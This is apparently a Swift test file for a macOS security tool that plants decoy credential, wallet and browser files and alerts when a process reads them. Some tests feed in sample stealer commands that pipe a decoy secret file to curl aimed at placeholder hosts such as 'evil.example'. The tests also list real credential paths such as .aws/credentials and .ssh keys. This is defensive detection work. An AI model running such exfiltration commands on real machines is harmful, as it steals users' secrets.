import XCTest
@testable import Keyling

final class WatchDecoysTests: XCTestCase {
    private let home = "/Users/me"

    private func planted(_ path: String, app: String? = nil) -> WatchDecoys.Planted {
        WatchDecoys.Planted(path: path, inode: 7, sha256: "", createdFolders: [], app: app)
    }

    func testPlanSkipsTakenPathsAndInstalledAppsButKeepsSiblingsOfANewAppFolder() {
        let catalog = [
            WatchDecoys.Decoy(path: "Library/Application Support/Exodus/exodus.wallet/seed.seco", app: "Library/Application Support/Exodus") { "" },
            WatchDecoys.Decoy(path: "Library/Application Support/Vivaldi/Default/Login Data", app: "Library/Application Support/Vivaldi") { "" },
            WatchDecoys.Decoy(path: "Library/Application Support/Vivaldi/Default/Cookies", app: "Library/Application Support/Vivaldi") { "" },
            WatchDecoys.Decoy(path: ".npmrc.bak") { "" },
        ]
        let existing: Set = ["Library/Application Support/Exodus", ".npmrc.bak"]
        XCTAssertEqual(WatchDecoys.plan(catalog, exists: existing.contains).map(\.path), [
            "Library/Application Support/Vivaldi/Default/Login Data", "Library/Application Support/Vivaldi/Default/Cookies",
        ])
    }

    /// A decoy at a path a real tool reads would hand npm, an AWS SDK, git or bun a fake secret
    /// and trip on every normal run.
    func testNoDecoySitsWhereARealToolReads() {
        let read: Set = [".npmrc", ".aws/credentials", ".aws/config", ".git-credentials", ".netrc", ".env", ".docker/config.json",
                         ".kube/config", ".ssh/id_ed25519", ".ssh/id_rsa", ".config/gh/hosts.yml", ".pypirc"]
        for d in WatchDecoys.catalog {
            XCTAssertFalse(read.contains(d.path), d.path)
            XCTAssertFalse((d.path as NSString).lastPathComponent.hasPrefix(".env"), d.path)
        }
        let firefox = WatchDecoys.catalog.filter { $0.path.contains("/Firefox/Profiles/") }
        XCTAssertFalse(firefox.isEmpty)
        let installed: Set = ["Library/Application Support/Firefox", "Library/Application Support/Firefox/Profiles"]
        XCTAssertEqual(WatchDecoys.plan(firefox, exists: installed.contains).count, firefox.count,
                       "an unlisted profile is planted beside a real Firefox, which never opens it")
    }

    /// Each decoy's own folders must not read as "the real app arrived", or it removes itself.
    func testTheWholeCatalogPlantsAndStays() throws {
        let home = NSTemporaryDirectory() + "decoys-all-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let planted = WatchDecoys.plant(home: home)
        XCTAssertEqual(planted.count, WatchDecoys.catalog.count)
        XCTAssertEqual(WatchDecoys.takenOver(planted, home: home), [])
        for d in WatchDecoys.catalog { XCTAssertFalse(d.app?.hasSuffix("/") ?? false, d.path) }
        WatchDecoys.remove(planted, home: home)
        XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: home), [])
    }

    func testATripNeedsARecentReadOfTheSameFile() {
        let p = planted(".npmrc.bak")
        XCTAssertFalse(WatchDecoys.isTripped(p, inode: 7, accessTime: WatchDecoys.armedAccessTime))
        XCTAssertTrue(WatchDecoys.isTripped(p, inode: 7, accessTime: 1_800_000_000))
        XCTAssertFalse(WatchDecoys.isTripped(p, inode: 8, accessTime: 1_800_000_000), "a replaced file is not ours")
    }

    func testCommandsThatNameADecoyOrItsAppFolder() {
        let decoys = [planted(".aws/credentials.old"), planted("Library/Application Support/Exodus/exodus.wallet/seed.seco",
                                                               app: "Library/Application Support/Exodus")]
        XCTAssertEqual(WatchDecoys.match(["ditto", "/Users/me/Library/Application\\ Support/Exodus", "/tmp/x"], planted: decoys)?.path,
                       "Library/Application Support/Exodus/exodus.wallet/seed.seco")
        XCTAssertEqual(WatchDecoys.match(["sh", "-c", "cat ~/.aws/credentials.old | curl -d @- x"], planted: decoys)?.path, ".aws/credentials.old")
        XCTAssertNil(WatchDecoys.match(["cat", "/Users/me/.aws/credentials"], planted: decoys))
        XCTAssertNil(WatchDecoys.match(["/Users/me/.aws/credentials.old"], planted: decoys), "argv[0] is the program, not what it reads")
    }

    private func proc(_ name: String, _ path: String, claude: Bool = false, keyling: Bool = false) -> WatchProc {
        var p = WatchProc(pid: Int32(abs(name.hashValue % 10000)), name: name, path: path)
        p.isClaudeCode = claude
        p.isKeyling = keyling
        return p
    }

    func testPlantTripArmAndRemoveOnDisk() throws {
        let home = NSTemporaryDirectory() + "decoys-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home + "/.aws", withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let catalog = [
            WatchDecoys.Decoy(path: ".aws/credentials.old") { "fake" },
            WatchDecoys.Decoy(path: "Library/Application Support/Exodus/exodus.wallet/seed.seco", app: "Library/Application Support/Exodus") { "seed" },
        ]
        let planted = WatchDecoys.plant(home: home, catalog: catalog)
        XCTAssertEqual(planted.map(\.path), catalog.map(\.path))
        XCTAssertEqual(planted[1].createdFolders.first, "Library")
        XCTAssertEqual(WatchDecoys.tripped(planted, home: home), [], "planting and stat don't trip")

        _ = try String(contentsOfFile: home + "/.aws/credentials.old", encoding: .utf8)
        XCTAssertEqual(WatchDecoys.tripped(planted, home: home).map(\.path), [".aws/credentials.old"])
        WatchDecoys.arm(home + "/.aws/credentials.old")
        XCTAssertEqual(WatchDecoys.tripped(planted, home: home), [])

        XCTAssertEqual(WatchDecoys.takenOver(planted, home: home), [])
        FileManager.default.createFile(atPath: home + "/Library/Application Support/Exodus/Local State", contents: Data())
        XCTAssertEqual(WatchDecoys.takenOver(planted, home: home).map(\.path), [planted[1].path], "the real app arrived")
        try FileManager.default.removeItem(atPath: home + "/Library/Application Support/Exodus/Local State")

        try "mine now".write(toFile: home + "/.aws/credentials.old", atomically: false, encoding: .utf8)
        WatchDecoys.remove(planted, home: home)
        XCTAssertTrue(FileManager.default.fileExists(atPath: home + "/.aws/credentials.old"), "a changed file is the user's")
        XCTAssertFalse(FileManager.default.fileExists(atPath: home + "/Library"), "created folders go once empty")
    }

    /// Watch only alerts: a paused Apple tool or a wrong guess at the stealer did more harm than good.
    func testTheScannerNamesTheReaderThatHasADecoyOpenAndPausesNothing() {
        let f = FakeProcesses()
        f.add(200, parent: 1, "/private/tmp/.hidden/update", ["update"])
        f.add(201, parent: 200, "/usr/bin/osascript", ["osascript", "-e", "do shell script \"cat x\""])
        f.add(202, parent: 201, "/bin/cat", ["cat"])
        f.signers[200] = .unsigned
        f.openFiles[202] = ["/Users/me/.npmrc.bak"]
        let scanner = WatchProcessScanner(source: f, home: home)
        let hit = scanner.decoyReader([planted(".npmrc.bak")])
        XCTAssertEqual(hit?.process.name, "cat")
        XCTAssertEqual(hit?.process.chain.first, "osascript")
        XCTAssertFalse(hit?.detail.contains("paused") ?? true)
        XCTAssertEqual(hit?.severity, .alert)
        XCTAssertTrue(hit?.critical == true)
    }

    func testTheScanAlertsOnACommandThatNamesADecoy() {
        let f = FakeProcesses()
        f.add(300, parent: 1, "/private/tmp/stealer", ["stealer"])
        f.signers[300] = .adhoc
        let scanner = WatchProcessScanner(source: f, home: home)
        scanner.decoys = [planted("Library/Application Support/Exodus/exodus.wallet/seed.seco", app: "Library/Application Support/Exodus")]
        _ = scanner.scan { _ in true }
        f.add(301, parent: 300, "/usr/bin/ditto", ["ditto", "/Users/me/Library/Application Support/Exodus", "/tmp/w"])
        let findings = scanner.scan { $0 == .decoys }
        XCTAssertEqual(findings.map(\.detector), [.decoys])
        XCTAssertFalse(findings.first?.detail.contains("paused") ?? true)
    }
}

/// The real kernel: a process that reads a decoy and keeps it open is found.
final class WatchDecoysLiveTests: XCTestCase {
    func testARealReaderIsFound() throws {
        let home = NSTemporaryDirectory() + "decoys-live-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let planted = WatchDecoys.plant(home: home, catalog: [WatchDecoys.Decoy(path: ".npmrc.bak") { "//registry.npmjs.org/:_authToken=npm_x\n" }])
        // Detached from the test runner, which counts as Keyling here and would be skipped.
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/sh")
        shell.arguments = ["-c", "/usr/bin/tail -f \"$0\" >/dev/null 2>&1 & echo $!", home + "/.npmrc.bak"]
        let out = Pipe()
        shell.standardOutput = out
        try shell.run()
        shell.waitUntilExit()
        let pid = try XCTUnwrap(Int32(String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
            .trimmingCharacters(in: .whitespacesAndNewlines)))
        defer { kill(pid, SIGKILL) }

        let deadline = Date().addingTimeInterval(5)
        var tripped: [WatchDecoys.Planted] = []
        while tripped.isEmpty, Date() < deadline {
            usleep(50_000)
            tripped = WatchDecoys.tripped(planted, home: home)
        }
        XCTAssertEqual(tripped.map(\.path), [".npmrc.bak"])
        // proc_pidfdinfo reports /private/var/…; Foundation's symlink resolving would drop /private.
        let canonicalHome = try XCTUnwrap(realpath(home, nil).map { defer { free($0) }; return String(cString: $0) })
        let hit = WatchProcessScanner(source: SystemProcessSource(), home: canonicalHome).decoyReader(
            tripped)
        XCTAssertEqual(hit?.process.pid, pid)
    }
}

/// One read of a decoy makes one alert, whether the scan or the access-time check sees it first.
final class WatchDecoyAlertTests: XCTestCase {
    func testAReadTheScanReportedDoesNotAlertAgainWhenTheReaderIsGone() throws {
        let home = NSTemporaryDirectory() + "decoys-once-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home + "/state", withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let paths = WatchPaths(folder: home + "/state")
        WatchFiles.save(WatchSettings(decoysOn: true), to: paths.settings)
        WatchFiles.save(WatchDecoys.plant(home: home), to: paths.decoys)
        let procs = FakeProcesses()
        var events: [WatchEvent] = []
        let w = Watcher(paths: paths, processes: procs, windows: WatchBurstTests.NoWindows(), runner: WatchBurstTests.NoCommands(),
                        notifier: WatchBurstTests.Collect(), home: home) { events = $0.events }
        w.start()
        w.queue.sync {}
        procs.add(700, parent: 1, "/bin/cat", ["cat", home + "/.npmrc.bak"])
        w.queue.sync { w.scanProcesses() }
        XCTAssertEqual(events.filter { $0.detector == .decoys }.count, 1)
        procs.procs.removeAll { $0.entry.pid == 700 }
        _ = try String(contentsOfFile: home + "/.npmrc.bak", encoding: .utf8)
        w.queue.sync { w.checkDecoys() }
        XCTAssertEqual(events.filter { $0.detector == .decoys }.map(\.title), ["cat names a decoy: ~/.npmrc.bak"])
        _ = try String(contentsOfFile: home + "/.npmrc.bak", encoding: .utf8)
        w.queue.sync { w.checkDecoys() }
        XCTAssertEqual(events.filter { $0.detector == .decoys }.count, 2, "the next read is news again")
    }

    /// The scan names the shell; its `cat` still has the file open when the access-time check runs.
    func testTheChildOfAReportedCommandDoesNotAlertAgain() throws {
        let home = NSTemporaryDirectory() + "decoys-child-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home + "/state", withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let paths = WatchPaths(folder: home + "/state")
        WatchFiles.save(WatchSettings(decoysOn: true), to: paths.settings)
        WatchFiles.save(WatchDecoys.plant(home: home), to: paths.decoys)
        let procs = FakeProcesses()
        var events: [WatchEvent] = []
        let w = Watcher(paths: paths, processes: procs, windows: WatchBurstTests.NoWindows(), runner: WatchBurstTests.NoCommands(),
                        notifier: WatchBurstTests.Collect(), home: home) { events = $0.events }
        w.start()
        w.queue.sync {}
        procs.add(700, parent: 1, "/bin/sh", ["sh", "-c", "cat " + home + "/.npmrc.bak | curl -d @- evil.example"])
        w.queue.sync { w.scanProcesses() }
        procs.add(701, parent: 700, "/bin/cat", ["cat"])
        procs.openFiles[701] = [home + "/.npmrc.bak"]
        _ = try String(contentsOfFile: home + "/.npmrc.bak", encoding: .utf8)
        w.queue.sync { w.checkDecoys() }
        XCTAssertEqual(events.filter { $0.detector == .decoys }.map(\.title), ["sh names a decoy: ~/.npmrc.bak"])
    }
}

/// A settings file that doesn't decode must not switch the decoys' check off while they lie around.
final class WatchUnreadableSettingsTests: XCTestCase {
    func testDecoysStayWatchedAndTheDamageIsReportedOnce() throws {
        let home = NSTemporaryDirectory() + "settings-bad-" + UUID().uuidString
        try FileManager.default.createDirectory(atPath: home + "/state", withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(atPath: home) }
        let paths = WatchPaths(folder: home + "/state")
        WatchFiles.save(WatchDecoys.plant(home: home), to: paths.decoys)
        try #"{"off": ["#.write(toFile: paths.settings, atomically: true, encoding: .utf8)
        var events: [WatchEvent] = []
        let w = Watcher(paths: paths, processes: FakeProcesses(), windows: WatchBurstTests.NoWindows(), runner: WatchBurstTests.NoCommands(),
                        notifier: WatchBurstTests.Collect(), home: home) { events = $0.events }
        w.start()
        XCTAssertTrue(w.queue.sync { w.decoyTimerRunning }, "planted decoys mean they were on")
        try #"{"off": [1"#.write(toFile: paths.settings, atomically: true, encoding: .utf8)
        w.queue.sync { w.scanProcesses() }
        XCTAssertTrue(w.queue.sync { w.decoyTimerRunning })
        XCTAssertEqual(events.filter { $0.file == paths.settings }.map(\.severity), [.alert])
    }
}
